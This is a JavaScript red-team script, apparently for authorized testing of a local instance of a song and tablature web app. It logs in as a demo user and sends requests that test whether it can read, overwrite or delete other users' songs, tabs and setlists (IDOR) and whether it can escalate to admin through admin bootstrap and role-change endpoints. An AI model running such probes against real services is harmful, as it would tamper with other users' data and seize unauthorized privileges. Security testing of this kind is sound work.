import { Client } from './lib.mjs';
const d = new Client('demo');
let r = await d.login('demo@ontabs.local','1234'); console.log('demo login', r.status, r.setCookie);
r = await d.req('GET','/api/auth/me'); console.log('me', r.status, JSON.stringify(r.json));
r = await d.req('GET','/api/songs?pageSize=100'); console.log('songs', r.status, r.json?.items?.length ?? JSON.stringify(r.json).slice(0,200), (r.json?.items||r.json?.songs||[]).map(s=>s.id+':'+s.userId).join(','));
// IDOR: other user's song from real data
const fs = await import('node:fs');
const store = JSON.parse(fs.readFileSync('/tmp/redteam-a/store.orig.json','utf8'));
const other = store.songs.find(s=>s.userId!=='system');
const otherTab = store.tablatures.find(t=>t.userId && t.userId!=='system');
const otherSet = store.setlists[0];
console.log('target song', other.id, other.userId, 'tab', otherTab.id, 'set', otherSet.id);
for (const [m,p,b] of [['GET',`/api/songs/${other.id}`],['GET',`/api/songs/${other.tabId}`],['GET',`/api/tabs/${otherTab.id}`],['GET',`/api/tabs/${otherTab.songId}`],['DELETE',`/api/songs/${other.id}`],['GET',`/api/setlists/${otherSet.id}`],['PUT',`/api/setlists/${otherSet.id}`,{name:'pwn',items:[]}],['DELETE',`/api/setlists/${otherSet.id}`],['GET',`/api/media/audio/${other.id}`],['POST','/api/tabs',{...otherTab, title:'pwn'}],['POST','/api/tabs',{songId:other.id,id:otherTab.id,notes:[],title:'pwn',instrument:'guitar'}]]) {
  r = await d.req(m,p,b); console.log(m,p,r.status,(r.text||'').slice(0,150));
}
// escalation
for (const [m,p,b] of [['POST','/api/admin/bootstrap',{email:'demo@ontabs.local',role:'admin'}],['POST','/api/admin/users/usr_demo_qa/role',{role:'admin'}],['POST','/api/plans/select',{planCode:'free'}],['POST','/api/account/delete',{confirm:'EXCLUIR MINHA CONTA',password:'1234'}],['POST','/api/auth/email/request-verification',{}],['POST','/api/auth/email/verify',{token:'x'}],['GET','/api/admin/metrics'],['GET','/api/admin/audit'],['POST','/api/auth/change-password',{currentPassword:'1234',newPassword:'abcdefgh123'}],['POST','/api/account/password',{currentPassword:'1234',newPassword:'abcdefgh123'}],['POST','/api/auth/logout-all',{}]]) {
  r = await d.req(m,p,b); console.log(m,p,r.status,(r.text||'').slice(0,150));
}
r = await d.req('GET','/api/auth/me'); console.log('me after logout-all', r.status);
